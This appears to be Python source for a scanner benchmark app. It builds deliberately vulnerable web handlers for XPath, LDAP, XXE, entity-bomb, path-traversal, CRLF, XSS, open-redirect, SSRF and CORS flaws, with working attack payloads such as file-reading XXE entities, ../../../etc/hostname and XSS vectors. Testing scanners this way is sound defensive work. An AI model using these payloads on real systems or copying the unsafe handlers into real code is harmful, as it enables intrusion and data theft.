            predicate = f"name='{user}' and password='{password}'"
        try:
            found = xpath_select(ctx.staff, predicate)
        except XPathError as error:
            return page("Staff sign-in", "<pre>javax.xml.xpath.XPathExpressionException: javax.xml.transform."
                                          f"TransformerException: {html.escape(_xalan(error))}</pre>", status=500)
        if found:
            return page("Staff area", f"<p>Welcome back, {html.escape(found[0]['name'])}.</p>")
        return page("Staff sign-in", "<p class=error>Unknown user or wrong password.</p>")
    return handler


def _xalan(error):
    text = str(error)
    if "Invalid expression" in text:
        return "misquoted literal... expected single quote!"
    if "Extra tokens" in text:
        return "Extra illegal tokens"
    return "Expected ], but found: "


def _xpath_login_attack(probe, case):
    hit = probe.send(case, {case.n("username"): "' or '1'='1", case.n("password"): "' or '1'='1"})
    return "Welcome back" in hit.body


variant("xpath-injection", "xpath-login", "form", [P("username", "ada"), P("password", "not-my-password")],
        _xpath_login, _xpath_login_attack, "A staff sign-in checks credentials with an XPath query over an XML "
        "user store.", extras=False, exempt=frozenset({"error-disclosure"}))


def _xpath_search(ctx, case, safe):
    def handler(request):
        name = request.arg(case.param, case.location)
        predicate = f"contains(name, {xpath_literal(name)})" if safe else f"contains(name, '{name}')"
        try:
            found = xpath_select(ctx.staff, predicate)
        except XPathError:
            return error_page()
        return page("Staff directory", rows_html([(i + 1, s["name"], s["team"]) for i, s in enumerate(found)],
                                                 ("#", "Name", "Team")), user=request.user)
    return handler


def _xpath_search_attack(probe, case):
    hit = probe.send(case, {case.param: "zz') or ('1'='1"})
    miss = probe.send(case, {case.param: "zz') or ('1'='2"})
    return count_rows(hit.body) > 0 and count_rows(miss.body) == 0


variant("xpath-injection", "xpath-search", "query", [P("name", "ada")], _xpath_search, _xpath_search_attack,
        "A directory search puts the name into an XPath contains() without escaping.")


def _ldap_login(ctx, case, safe):
    def handler(request):
        user = request.arg(case.n("username"), case.location)
        password = request.arg(case.n("password"), case.location)
        if safe:
            user, password = ldap_escape(user), ldap_escape(password)
        try:
            found = ldap_match(ctx.directory, f"(&(uid={user})(userPassword={password}))")
        except LdapError as error:
            return page("Intranet sign-in", f"<p class=error>{html.escape(str(error))}</p>", status=500)
        if found:
            return page("Intranet", f"<p>Welcome back, {html.escape(found[0]['cn'])}.</p>")
        return page("Intranet sign-in", "<p class=error>Invalid credentials.</p>")
    return handler


def _ldap_attack(probe, case):
    return "Welcome back" in probe.send(case, {case.n("username"): "*", case.n("password"): "*"}).body


variant("ldap-injection", "ldap-login", "form", [P("username", "ada"), P("password", "not-my-password")],
        _ldap_login, _ldap_attack, "An intranet sign-in builds an LDAP filter from both fields.", extras=False)


# ==== XML: external entities and expansion ============================================================

def _xml_value(text, tag):
    try:
        root = ElementTree.fromstring(text)
    except ElementTree.ParseError as error:
        raise XmlRefused(f"malformed XML: {error}") from error
    found = root.find(f".//{tag}") if root.tag != tag else root
    return (found.text or "") if found is not None else ""


def _xxe(name, tag, respond, *, location="xml", blind=False):
    def make(ctx, case, safe):
        def handler(request):
            if location == "multipart":
                text = request.files.get(case.param, ("", ""))[1]
            else:
                text = request.body.decode("utf-8", "replace")
            try:
                value = _xml_value(expand_xml(text, resolve=not safe, fetch=fetch, limit=64_000), tag)
            except XmlRefused as error:
                return Reply(f"<error>{html.escape(str(error))}</error>", status=400, ctype="application/xml")
            except (XmlTooLarge, OSError):
                return Reply("<error>could not read document</error>", status=400, ctype="application/xml")
            return respond("" if blind else value)
        return handler
    return make


_PASSWD_ENTITY = '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY ent SYSTEM "file:///etc/hostname">]>'


def _xxe_attack(build):
    def attack(probe, case):
        return "app-7f9c" in probe.send_body(case, build(case)).body
    return attack


variant("xxe", "contact-import", "xml", [P("contact", "Ada Lovelace"), F("email", "ada@acme.test")],
        _xxe("Import", "contact",
             lambda v: Reply(f"<result><imported>{html.escape(v)}</imported></result>", ctype="application/xml")),
        _xxe_attack(lambda c: f'{_PASSWD_ENTITY}<import><contact>&ent;</contact><email>x@acme.test</email></import>'),
        "A contact import parses XML with external entities enabled and echoes a field.",
        template="<import><contact>{contact}</contact><email>{email}</email></import>")
variant("xxe", "soap-quote", "xml", [P("sku", "ACM-1001")],
        _xxe("Quote", "sku", lambda v: Reply(
            '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><soap:Fault>'
            f"<faultstring>No price for {html.escape(v)}</faultstring></soap:Fault></soap:Body></soap:Envelope>",
            status=500, ctype="text/xml; charset=utf-8")),
        _xxe_attack(lambda c: f'{_PASSWD_ENTITY}<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/'
                              'envelope/"><soap:Body><GetQuote><sku>&ent;</sku></GetQuote></soap:Body>'
                              '</soap:Envelope>'),
        "A SOAP endpoint resolves entities in the envelope and names the SKU in its fault.",
        template='<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><GetQuote>'
                 '<sku>{sku}</sku></GetQuote></soap:Body></soap:Envelope>')
_SVG = ('<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><title>{}</title>'
        '<rect width="64" height="64" fill="#36c"/></svg>')
variant("xxe", "svg-logo", "multipart", [P("logo", _SVG.format("Acme logo"))],
        _xxe("Logo", "{http://www.w3.org/2000/svg}title",
             lambda v: page("Logo", f"<p>Uploaded logo “{html.escape(v)}”.</p>"), location="multipart"),
        lambda probe, case: "app-7f9c" in probe.send(case, {case.param: _PASSWD_ENTITY.replace("r [", "svg [")
                                                           + _SVG.format("&ent;")}).body,
        "A logo upload reads the SVG's title with a parser that resolves entities.", extras=False,
        files=(("logo", "logo.svg", "image/svg+xml", None),))


def _oob_attack(probe, case):
    with probe.listener() as listener:
        entity = f'<?xml version="1.0"?><!DOCTYPE e [<!ENTITY ent SYSTEM "{listener.url}">]>'
        probe.send_body(case, entity + "<event><type>&ent;</type></event>")
        return listener.hit()


variant("xxe", "blind-event", "xml", [P("type", "invoice.paid")],
        _xxe("Event", "type", lambda v: Reply("<accepted/>", status=202, ctype="application/xml"), blind=True),
        _oob_attack, "A webhook receiver resolves entities but shows nothing; only an out-of-band fetch tells.",
        template="<event><type>{type}</type></event>")


def _bomb(ctx, case, safe, kind):
    def handler(request):
        text = request.body.decode("utf-8", "replace")
        size = _xml_expansion(text) if kind == "xml" else _yaml_expansion(text)
        if size > 1_000_000:
            if safe:
                return Reply("error: document too large after expansion\n", status=400, ctype="text/plain")
            return Reply("error: out of memory\n", status=500, ctype="text/plain", delay=ctx.bomb_seconds)
        return Reply("accepted\n", ctype="text/plain")
    return handler


def _xml_expansion(text):
    sizes = {}
    for match in re.finditer(r'<!ENTITY\s+([\w.-]+)\s+"([^"]*)"\s*>', text):
        value = match.group(2)
        sizes[match.group(1)] = sum(sizes.get(ref, 0) for ref in re.findall(r"&([\w.-]+);", value)) + len(
            re.sub(r"&[\w.-]+;", "", value))
    return sum(sizes.get(ref, 0) for ref in re.findall(r"&([\w.-]+);", text.split("]>")[-1])) + len(text)


def _yaml_expansion(text):
    sizes = {}
    for line in text.splitlines():
        match = re.match(r"\s*[\w-]+:\s*&(\w+)\s*\[(.*)\]\s*$", line)
        if match:
            items = [i.strip() for i in match.group(2).split(",") if i.strip()]
            sizes[match.group(1)] = sum(sizes.get(i[1:], 0) if i.startswith("*") else len(i) for i in items)
    return max(sizes.values(), default=0) + len(text)


def _bomb_attack(body):
    def attack(probe, case):
        return probe.send_body(case, body).seconds >= probe.bomb_seconds * 0.8
    return attack


_LAUGHS = ('<?xml version="1.0"?><!DOCTYPE feed [<!ENTITY ha "ha">'
           + "".join(f'<!ENTITY ha{i} "{("&ha" + (str(i - 1) if i > 1 else "") + ";") * 10}">' for i in range(1, 8))
           + ']><feed><title>&ha7;</title></feed>')
_ALIASES = "a: &a [\"x\",\"x\",\"x\",\"x\",\"x\",\"x\",\"x\",\"x\"]\n" + "".join(
    f"{chr(98 + i)}: &{chr(98 + i)} [" + ",".join([f"*{chr(97 + i)}"] * 8) + "]\n" for i in range(7))
variant("entity-expansion", "feed-import", "xml", [P("title", "Release notes")],
        lambda ctx, case, safe: _bomb(ctx, case, safe, "xml"), _bomb_attack(_LAUGHS),
        "A feed import expands nested entities with no limit.", template="<feed><title>{title}</title></feed>")
variant("entity-expansion", "yaml-config", "yaml", [P("name", "nightly")],
        lambda ctx, case, safe: _bomb(ctx, case, safe, "yaml"), _bomb_attack(_ALIASES),
        "A pipeline config upload expands YAML aliases with no limit.", template="name: {name}\nsteps: [build, test]\n")


# ==== Path traversal ==================================================================================

def _serve_file(content, case, as_json=False, name=""):
    if content is None:
        return (json_reply({"error": "not found"}, status=404) if as_json
                else page("Not found", "<p>No such file.</p>", status=404))
    if as_json:
        return json_reply({"name": name, "content": content})
    return Reply(content, ctype="text/plain; charset=utf-8")


def _inside(path, root):
    return posixpath.commonpath([path, root]) == root


def _traversal(resolver, *, as_json=False):
    def make(ctx, case, safe):
        def handler(request):
            value = str(request.arg(case.param, case.location))
            target = resolver(value, safe)
            return _serve_file(read_file(target) if target else None, case, as_json, value)
        return handler
    return make


def _join(value, safe):
    target = posixpath.normpath(posixpath.join(FILE_ROOT, value))
    return target if not safe or _inside(target, FILE_ROOT) else None


def _prefix(value, safe):
    if safe:
        value = posixpath.normpath(value)
    if not value.startswith(FILE_ROOT):
        return None
    return posixpath.normpath(value)


def _strip_once(value, safe):
    if safe:
        return None if ".." in value.split("/") or ".." in value else _join(value, True)
    return posixpath.normpath(posixpath.join(FILE_ROOT, value.replace("../", "")))


def _double_decode(value, safe):
    if safe:
        value = unquote(value)
        return None if ".." in value else _join(value, True)
    if ".." in value:
        return None
    return posixpath.normpath(posixpath.join(FILE_ROOT, unquote(value)))


def _windows(value, safe):
    target = ntpath.normpath(ntpath.join(WINDOWS_ROOT, value.replace("/", "\\")))
    if safe and not target.lower().startswith(WINDOWS_ROOT + "\\"):
        return None
    return target


def _hostname_attack(value):
    def attack(probe, case):
        return "app-7f9c" in probe.send(case, {case.param: value}).body
    return attack


variant("path-traversal", "download-join", "query", [P("file", "welcome.txt")], _traversal(_join),
        _hostname_attack("../../../etc/hostname"), "A download handler joins the name to its folder unchecked.")
variant("path-traversal", "prefix-check", "query", [P("path", "/srv/acme/files/welcome.txt")], _traversal(_prefix),
        _hostname_attack("/srv/acme/files/../../../etc/hostname"),
        "A file viewer checks that the path starts with its folder before normalising it.")
variant("path-traversal", "strip-once", "query", [P("file", "q3-report.txt")], _traversal(_strip_once),
        _hostname_attack("....//....//....//etc/hostname"), "A filter removes ../ once, so ....// becomes ../.")
variant("path-traversal", "double-decode", "query", [P("file", "handbook.txt")], _traversal(_double_decode),
        _hostname_attack("%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fhostname"),
        "A check runs before a second URL decoding.")
variant("path-traversal", "windows-join", "query", [P("file", "welcome.txt")], _traversal(_windows),
        lambda probe, case: "[fonts]" in probe.send(case, {case.param: "..\\..\\..\\windows\\win.ini"}).body,
        "A .NET download handler joins the name with Path.Combine.")


def _exists(ctx, case, safe):
    def handler(request):
        target = _join(str(request.arg(case.param, case.location)), safe)
        return json_reply({"exists": bool(target and read_file(target) is not None)})
    return handler


def _exists_attack(probe, case):
    hit = probe.send(case, {case.param: "../../../etc/hostname"})
    miss = probe.send(case, {case.param: "../../../etc/no-such-file"})
    return '"exists": true' in hit.body and '"exists": false' in miss.body


variant("path-traversal", "exists-only", "query", [P("file", "welcome.txt")], _exists, _exists_attack,
        "An upload check says only whether a file exists, anywhere on the disk.")
variant("path-traversal", "json-attachment", "json", [P("file", "q3-report.txt")], _traversal(_join, as_json=True),
        _hostname_attack("../../../etc/hostname"), "A JSON API returns an attachment's content by name.")

_TUTORIAL = ("<p>Every account on a Linux host has a line in <code>/etc/passwd</code>. The first lines of a "
             "fresh install look like this:</p><pre>root:x:0:0:root:/root:/bin/bash\n"
             "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin</pre><p>The fields are separated by colons.</p>")


def _tutorial(ctx, case):
    sections = {"accounts": _TUTORIAL, "groups": "<p>Groups live in <code>/etc/group</code>.</p>"}
    return lambda request: page("Linux basics", sections.get(request.arg(case.param, case.location),
                                                             sections["accounts"]), user=request.user)


decoy("path-traversal", "tutorial", "query", [P("topic", "accounts")], _tutorial,
      _hostname_attack("../../../etc/hostname"),
      "A tutorial page always shows an example /etc/passwd, whatever the section asked for.", copies=2)


# ==== Header injection ================================================================================

def _strip(value):
    return re.sub(r"[\r\n]", "", value)


def _crlf_disposition(ctx, case, safe):
    def handler(request):
        name = str(request.arg(case.param, case.location))
        value = (f"attachment; filename*=UTF-8''{quote(_strip(name))}.csv" if safe
                 else f'attachment; filename="{name}.csv"')
        return Reply("id,amount\n1,120\n", ctype="text/csv", fields=(("Content-Disposition", value),), raw=not safe)
    return handler


def _crlf_cookie(ctx, case, safe):
    def handler(request):
        lang = str(request.arg(case.param, case.location))
        value = (lang if lang in ("en", "fr", "de") else "en") if safe else lang
        return page("Language", "<p>Language updated.</p>", user=request.user, raw=not safe,
                    fields=(("Set-Cookie", f"locale={value}; Path=/; HttpOnly; SameSite=Lax"),))
    return handler


def _crlf_location(ctx, case, safe):
    def handler(request):
        target = str(request.arg(case.param, case.location))
        location = "/app/" + (quote(_strip(target)) if safe else target)
        return Reply(b"", status=302, fields=(("Location", location),), raw=not safe)
    return handler


def _crlf_attack(probe, case):
    response = probe.send(case, {case.param: case.sample(case.param) + "\r\nX-Oracle: crlf\r\nX-Pad: x"})
    return response.header("X-Oracle") == "crlf"


variant("crlf-injection", "download-filename", "query", [P("filename", "invoices")], _crlf_disposition, _crlf_attack,
        "A CSV export writes the file name into Content-Disposition as given.")
variant("crlf-injection", "locale-cookie", "query", [P("lang", "en")], _crlf_cookie, _crlf_attack,
        "A language switch writes the value into Set-Cookie as given.", exempt=frozenset({"cookie-poisoning"}))
variant("crlf-injection", "redirect-location", "query", [P("next", "reports")], _crlf_location, _crlf_attack,
        "A redirect appends the value to Location without encoding it.")


# ==== Reflected XSS ===================================================================================

XSS = "<svg onload=alert(7)>"


def _xss_page(title, body, request, status=200):
    return no_csp(page(title, body, user=request.user, status=status))


def _reflect(title, render, *, status=200):
    def make(ctx, case, safe):
        def handler(request):
            value = str(request.arg(case.param, case.location))
            return _xss_page(title, render(value, safe), request, status)
        return handler
    return make


def _html_attack(payload, check=None):
    def attack(probe, case):
        response = probe.send(case, {case.param: payload})
        return response.header("Content-Type").startswith("text/html") and (
            check(response.body) if check else payload in response.body)
    return attack


def _esc(value, safe):
    return html.escape(value) if safe else value


variant("xss-reflected", "search-echo", "query", [P("search", "roadmap")],
        _reflect("Search", lambda v, s: f"<p>Results for <strong>{_esc(v, s)}</strong></p><p>No matches.</p>"),
        _html_attack(XSS), "A search page echoes the query in the page.", exempt=CSP_EXEMPT)
variant("xss-reflected", "attribute", "query", [P("search", "roadmap")],
        _reflect("Search", lambda v, s: f'<form><input name="q" value="{html.escape(v) if s else v.replace("<", "").replace(">", "")}">'
                 "<button>Search</button></form>"),
        _html_attack('" autofocus onfocus="alert(7)', lambda body: 'value="" autofocus onfocus="alert(7)"' in body),
        "A search box puts the query in an attribute with only angle brackets removed.", exempt=CSP_EXEMPT)


def _state(value, safe):
    state = json.dumps({"view": value, "user": None})
    if safe:
        state = state.replace("<", "\\u003c").replace(">", "\\u003e").replace("&", "\\u0026")
    return f'<div id="board"></div><script nonce="@NONCE@">window.__STATE__ = {state};</script>'


variant("xss-reflected", "script-state", "query", [P("view", "board")], _reflect("Board", _state),
        _html_attack("</script>" + XSS), "A server-rendered app embeds its state as JSON in a script without "
        "escaping </script>.", exempt=CSP_EXEMPT)


def _back(value, safe):
    if safe and not (value.startswith("/") and not value.startswith("//")) and not value.startswith(("https://",
                                                                                                    "http://")):
        value = "/"
    return f'<p><a href="{html.escape(value)}">Back</a></p>'


variant("xss-reflected", "href-scheme", "query", [P("back", "/explore/")], _reflect("Details", _back),
        _html_attack("javascript:alert(7)", lambda body: 'href="javascript:alert(7)"' in body),
        "A back link takes any URL, javascript: included.", exempt=CSP_EXEMPT)


def _json_as_html(ctx, case, safe):
    def handler(request):
        value = str(request.arg(case.param, case.location))
        body = '{"error": "Unsupported message: ' + value.replace('"', '\\"') + '"}'
        reply = Reply(body, status=400, ctype=JSON if safe else HTML)
        return no_csp(reply)
    return handler


variant("xss-reflected", "json-as-html", "json", [P("text", "hello")], _json_as_html, _html_attack(XSS),
        "An API error echoes the input in JSON but labels the response text/html.", exempt=CSP_EXEMPT)
variant("xss-reflected", "not-found-echo", "query", [P("campaign", "spring-sale")],
        _reflect("Not found", lambda v, s: f"<p>We could not find the campaign {_esc(v, s)}.</p>", status=404),
        _html_attack(XSS), "A not-found page names the missing item.", exempt=CSP_EXEMPT)
variant("xss-reflected", "script-filter", "query", [P("search", "budget")],
        _reflect("Search", lambda v, s: f"<h2>{html.escape(v) if s else v.replace('<script>', '').replace('</script>', '')}</h2>"),
        _html_attack("<img src=x onerror=alert(7)>"), "A filter strips <script> tags and nothing else.",
        exempt=CSP_EXEMPT)
variant("xss-reflected", "comment-preview", "form", [P("text", "Looks good to me")],
        _reflect("Preview", lambda v, s: f'<div class="comment">{_esc(v, s)}</div>'), _html_attack(XSS),
        "A comment preview shows the posted text as HTML.", exempt=CSP_EXEMPT)


def _markdown(value, safe):
    def link(match):
        text, url = match.group(1), match.group(2)
        if safe and not re.match(r"(?:https?://|/)", url):
            url = "#"
        return f'<a href="{html.escape(url)}">{html.escape(text)}</a>'
    return "<p>" + re.sub(r"\[([^\]]*)\]\(([^)\s]*)\)", link, html.escape(value, quote=False)) + "</p>"


variant("xss-reflected", "markdown-link", "form", [P("markdown", "See [the docs](https://acme.test/docs)")],
        _reflect("Preview", _markdown),
        _html_attack("[x](javascript:alert`7`)", lambda body: 'href="javascript:alert`7`"' in body),
        "A Markdown preview escapes text but lets links use any scheme.", exempt=CSP_EXEMPT)


def _srcdoc(value, safe):
    inner = html.escape(f"<p>{html.escape(value)}</p>") if safe else f"<p>{html.escape(value)}</p>"
    return f'<iframe title="Message" srcdoc="{inner if safe else inner.replace(chr(34), "&quot;")}"></iframe>'


def _srcdoc_check(body):
    match = re.search(r'srcdoc="([^"]*)"', body)
    return bool(match) and XSS in html.unescape(match.group(1))


variant("xss-reflected", "srcdoc", "query", [P("text", "Welcome")], _reflect("Message", _srcdoc),
        _html_attack(XSS, _srcdoc_check), "An iframe's srcdoc holds the message escaped once, and srcdoc is "
        "decoded before it is parsed as HTML.", exempt=CSP_EXEMPT)
decoy("xss-reflected", "textarea", "query", [P("draft", "Notes")],
      lambda ctx, case: lambda request: _xss_page("Draft", f"<textarea>{html.escape(request.arg(case.param, case.location))}"
                                                           "</textarea>", request),
      _html_attack(XSS), "A draft is echoed inside a textarea, escaped.", exempt=CSP_EXEMPT)
decoy("xss-reflected", "json-echo", "query", [P("search", "roadmap")],
      lambda ctx, case: lambda request: json_reply({"query": request.arg(case.param, case.location), "results": []}),
      _html_attack(XSS), "A JSON API echoes the query as application/json with nosniff.")
decoy("xss-reflected", "plain-echo", "query", [P("search", "roadmap")],
      lambda ctx, case: lambda request: Reply(f"No results for {request.arg(case.param, case.location)}\n",
                                              ctype="text/plain; charset=utf-8"),
      _html_attack(XSS), "A text/plain response echoes the query.")


# ==== Stored XSS ======================================================================================

def _stored(title, field_title):
    def make(ctx, case, safe):
        store = ctx.state.setdefault(case.id, ["Thanks, looks great.", "Can we move this to Friday?"])
        lock = threading.Lock()

        def save(request):
            value = str(request.arg(case.param, case.location))[:300]
            with lock:
                store.append(value)
                # The whole thread is kept, so whether a stored value is still shown never depends on
                # how many requests other rules sent in between (a bound keeps memory in check).
                del store[:-5000]
            if case.location == "json":
                return json_reply({"saved": True, "view": case.related[0]})
            return page(title, f'<p>Saved. <a href="{case.related[0]}">See all {field_title}</a>.</p>',
                        user=request.user)

        def show(request):
            with lock:
                items = list(store)
            listing = "".join(f"<li>{html.escape(item) if safe else item}</li>" for item in items)
            return no_csp(page(title, f"<ul class=feed>{listing}</ul>", user=request.user))
        ctx.route("GET", case.related[0], show)
        return save
    return make


def _stored_attack(probe, case):
    marker = f"<svg onload=alert({len(case.id)})>"
    probe.send(case, {case.param: marker})
    return marker in probe.get(case.related[0]).body


variant("xss-stored", "comment-thread", "form", [P("text", "Great progress")], _stored("Comments", "comments"),
        _stored_attack, "Comments are shown on the thread page without escaping.", related=1, exempt=CSP_EXEMPT)
variant("xss-stored", "display-name", "json", [P("display", "Ada L.")], _stored("Team", "members"),
        _stored_attack, "A profile API stores a display name that the team page shows as HTML.", related=1,
        exempt=CSP_EXEMPT)
variant("xss-stored", "ticket-title", "multipart", [P("title", "Printer offline")], _stored("Tickets", "tickets"),
        _stored_attack, "A support form with an attachment stores a title that the queue shows as HTML.",
        related=1, exempt=CSP_EXEMPT, files=(("screenshot", "screen.png", "image/png", "PNG-DATA"),))


# ==== DOM-based XSS ===================================================================================

def _dom(script_bad, script_good):
    def make(ctx, case, safe):
        script = script_good if safe else script_bad
        return lambda request: no_csp(page("Welcome", '<div id="out" class="banner"></div>', user=request.user,
                                           script=script.replace("@PARAM@", case.param)))
    return make


def _dom_attack(probe, case):
    """The page's script: the bug writes a URL value into an HTML sink, the fix into text. A browser check
    (tests/check_wirezap_appbench_browser.mjs) runs the same exploit in Chrome."""
    body = probe.send(case, {}).body
    return bool(re.search(r"(innerHTML|outerHTML|document\.write|insertAdjacentHTML|setTimeout\(\s*\")", body))


_PARAMS = "(new URLSearchParams(location.search).get('@PARAM@') || '')"
variant("dom-xss", "query-innerhtml", "query", [P("text", "Welcome back")],
        _dom(f"document.getElementById('out').innerHTML = {_PARAMS};",
             f"document.getElementById('out').textContent = {_PARAMS};"),
        _dom_attack, "A banner writes a query parameter into innerHTML.", exempt=CSP_EXEMPT)
variant("dom-xss", "query-document-write", "query", [P("campaign", "spring")],
        _dom(f"document.write('<p>Campaign: ' + {_PARAMS} + '</p>');",
             f"document.getElementById('out').append('Campaign: ' + {_PARAMS});"),
        _dom_attack, "A tracking snippet writes a query parameter with document.write.", exempt=CSP_EXEMPT)
variant("dom-xss", "query-insert-adjacent", "query", [P("view", "inbox")],
        _dom(f"document.getElementById('out').insertAdjacentHTML('beforeend', '<b>' + {_PARAMS} + '</b>');",
             f"var b = document.createElement('b'); b.textContent = {_PARAMS}; document.getElementById('out').append(b);"),
        _dom_attack, "A view label is added with insertAdjacentHTML.", exempt=CSP_EXEMPT)
variant("dom-xss", "string-timer", "query", [P("view", "inbox")],
        _dom(f"function show(v) {{ document.getElementById('out').textContent = v; }}"
             f"setTimeout(\"show('\" + {_PARAMS} + \"')\", 10);",
             f"function show(v) {{ document.getElementById('out').textContent = v; }}"
             f"setTimeout(function () {{ show({_PARAMS}); }}, 10);"),
        _dom_attack, "A timer is given a string built from a query parameter.", exempt=CSP_EXEMPT)


# ==== Open redirect ===================================================================================

def _resolve_location(response, base):
    location = response.header("Location")
    if not location:
        return None
    return urlsplit(urljoin(base, location.replace("\\", "/"))).hostname


def _redirect_attack(payload, where="header"):
    def attack(probe, case):
        value = payload.replace("@ORIGIN@", probe.base)
        response = probe.send(case, {case.param: value})
        if where == "header":
            return response.status in (301, 302, 303, 307, 308) and _resolve_location(response, probe.base) == ORACLE_HOST
        if where == "script":
            match = re.search(r"location\.replace\((\"(?:\\.|[^\"\\])*\")\)", response.body)
            target = json.loads(match.group(1)) if match else ""
        elif where == "meta":
            match = re.search(r'http-equiv="refresh" content="0;\s*url=([^"]*)"', response.body)
            target = html.unescape(match.group(1)) if match else ""
        else:
            return False
        return bool(target) and urlsplit(urljoin(probe.base, target.replace("\\", "/"))).hostname == ORACLE_HOST
    return attack


def _local(value, request):
    """A safe redirect target: a path on this site, or the site's own origin."""
    value = value.strip()
    parts = urlsplit(value.replace("\\", "/"))
    if parts.scheme or parts.netloc:
        return value if f"{parts.scheme}://{parts.netloc}" == own_origin(request) and "@" not in parts.netloc else "/"
    return value if value.startswith("/") and not value.startswith(("//", "/\\")) else "/"


def _redirector(check):
    def make(ctx, case, safe):
        def handler(request):
            value = str(request.arg(case.param, case.location))
            target = _local(value, request) if safe else check(value, request)
            return Reply(b"", status=303 if case.method == "POST" else 302, fields=(("Location", target),))
        return handler
    return make


variant("open-redirect", "starts-with-slash", "query", [P("next", "/explore/")],
        _redirector(lambda v, r: v if v.startswith("/") else "/"), _redirect_attack("//oracle.invalid/x"),
        "A post-login redirect accepts anything that starts with a slash, // included.")
variant("open-redirect", "contains-host", "query", [P("next", "/app/")],
        _redirector(lambda v, r: v if v.startswith("/") or r.headers.get("host", "") in v else "/"),
        _redirect_attack("http://oracle.invalid/?@ORIGIN@"), "A redirect allows any URL that mentions the "
        "site's own host.")
variant("open-redirect", "backslash", "query", [P("next", "/settings")],
        _redirector(lambda v, r: v if v.startswith("/") and not v.startswith("//") else "/"),
        _redirect_attack("/\\oracle.invalid/x"), "A redirect refuses // but not /\\, which browsers treat alike.")
variant("open-redirect", "oauth-prefix", "query", [P("redirect_uri", "@ORIGIN@/oauth/done")],
        _redirector(lambda v, r: v if v.startswith(own_origin(r)) else "/oauth/error"),
        _redirect_attack("@ORIGIN@@oracle.invalid/"), "An OAuth callback check compares a prefix, so a user "
        "name part moves the host.")


def _script_redirect(ctx, case, safe):
    def handler(request):
        value = str(request.arg(case.param, case.location))
        target = _local(value, request) if safe else value
        script = f"location.replace({json.dumps(target)});"
        return page("Redirecting", f'<p>Redirecting you. <a href="{html.escape(target)}">Continue</a></p>',
                    script=script, user=request.user)
    return handler


variant("open-redirect", "script-redirect", "query", [P("next", "/app/")], _script_redirect,
        _redirect_attack("https://oracle.invalid/", "script"), "A single-page app's landing page redirects "
        "with location.replace to the URL it was given.")


def _meta_redirect(ctx, case, safe):
    def handler(request):
        value = str(request.arg(case.param, case.location))
        target = _local(value, request) if safe else value
        head = f'<meta http-equiv="refresh" content="0; url={html.escape(target)}">'
        return page("Redirecting", "<p>Redirecting you…</p>", head=head, user=request.user)
    return handler


variant("open-redirect", "meta-refresh", "query", [P("url", "/docs/")], _meta_redirect,
        _redirect_attack("https://oracle.invalid/", "meta"), "A redirect page uses a meta refresh to any URL.")
variant("open-redirect", "form-redirect", "form", [P("next", "/app/")],
        _redirector(lambda v, r: v), _redirect_attack("https://oracle.invalid/"),
        "A form handler redirects to the URL in a hidden field.")
def _interstitial(ctx, case):
    def handler(request):
        url = request.arg(case.param, case.location)
        if urlsplit(url).scheme not in ("http", "https"):
            return page("Leaving Acme", "<p>That link cannot be opened.</p>", status=400, user=request.user)
        return page("Leaving Acme", f'<p>You are leaving Acme. <a rel="noopener noreferrer" href="{html.escape(url)}">'
                                    "Continue</a></p>", user=request.user)
    return handler


decoy("open-redirect", "interstitial", "query", [P("url", "https://partner.example/")], _interstitial,
      _redirect_attack("https://oracle.invalid/"), "A leaving-the-site page shows a link; nothing redirects.",
      copies=2)


# ==== Server-side request forgery =====================================================================

_PARTNER = "hooks.partner.example"


def _fetcher(respond, policy):
    def make(ctx, case, safe):
        def handler(request):
            url = str(request.arg(case.param, case.location))
            host = urlsplit(url).hostname or ""
            if safe and ((policy == "allowlist" and host != _PARTNER) or (policy == "deny-private" and private(host))):
                return respond(None, "That address is not allowed.", request)
            try:
                status, body, ctype = fetch(url)
            except OSError as error:
                return respond(None, f"Could not fetch: {error}", request)
            return respond((status, body, ctype), None, request)
        return handler
    return make


def _ssrf_attack(probe, case):
    with probe.listener() as listener:
        probe.send(case, {case.param: listener.url})
        return listener.hit()


variant("ssrf", "webhook-test", "form", [P("url", "https://hooks.partner.example/acme")],
        _fetcher(lambda result, error, r: page("Webhook", f"<p>{html.escape(error)}</p>" if error else
                                               f"<p>Delivered: HTTP {result[0]}</p><pre>{html.escape(result[1][:200])}"
                                               "</pre>", user=r.user), "allowlist"),
        _ssrf_attack, "A webhook test sends a request to any URL and shows the answer.")
variant("ssrf", "avatar-import", "query", [P("src", "https://images.partner.example/a.png")],
        _fetcher(lambda result, error, r: page("Avatar", f"<p>{html.escape(error)}</p>" if error else
                                               f"<p>Imported {len(result[1])} bytes ({html.escape(result[2])}).</p>",
                                               user=r.user), "deny-private"),
        _ssrf_attack, "An avatar import fetches any URL; the fix refuses private and loopback addresses.")
variant("ssrf", "link-preview", "json", [P("url", "https://blog.partner.example/post")],
        _fetcher(lambda result, error, r: json_reply({"error": error}, status=422) if error else json_reply(
            {"title": (re.findall(r"<title>(.*?)</title>", result[1], re.S) or [""])[0][:120]}), "deny-private"),
        _ssrf_attack, "A link preview fetches the page to read its title.")
variant("ssrf", "blind-callback", "json", [P("callback", "https://hooks.partner.example/done")],
        _fetcher(lambda result, error, r: json_reply({"status": "accepted"}, status=202), "allowlist"),
        _ssrf_attack, "A job API calls back the URL it was given and says nothing about the answer.")


# ==== CORS ============================================================================================

def _cors(check):
    def make(ctx, case, safe):
        trusted = ("https://app.acme.test", "https://admin.acme.test")

        def handler(request):
            origin = request.headers.get("origin", "")
            allowed = origin in trusted if safe else (origin and check(origin))
            fields = (("Access-Control-Allow-Origin", origin), ("Access-Control-Allow-Credentials", "true"),
                      ("Vary", "Origin")) if allowed else (("Vary", "Origin"),)
            return json_reply({"account": "ada@acme.test", "balance": 1240, "card_last4": "6467"}, fields=fields)
        return handler
    return make


def _cors_attack(probe, case):
    for origin in ("http://oracle.invalid", "http://oracleacme.test", "null", "http://appxacme.test"):
        response = probe.send(case, {}, headers=(("Origin", origin),))
        if response.header("Access-Control-Allow-Origin") == origin and \
                response.header("Access-Control-Allow-Credentials") == "true":
            return True
    return False


variant("cors-reflection", "reflect-any", "page", [], _cors(lambda o: True), _cors_attack,
        "An API echoes any Origin and allows credentials.")
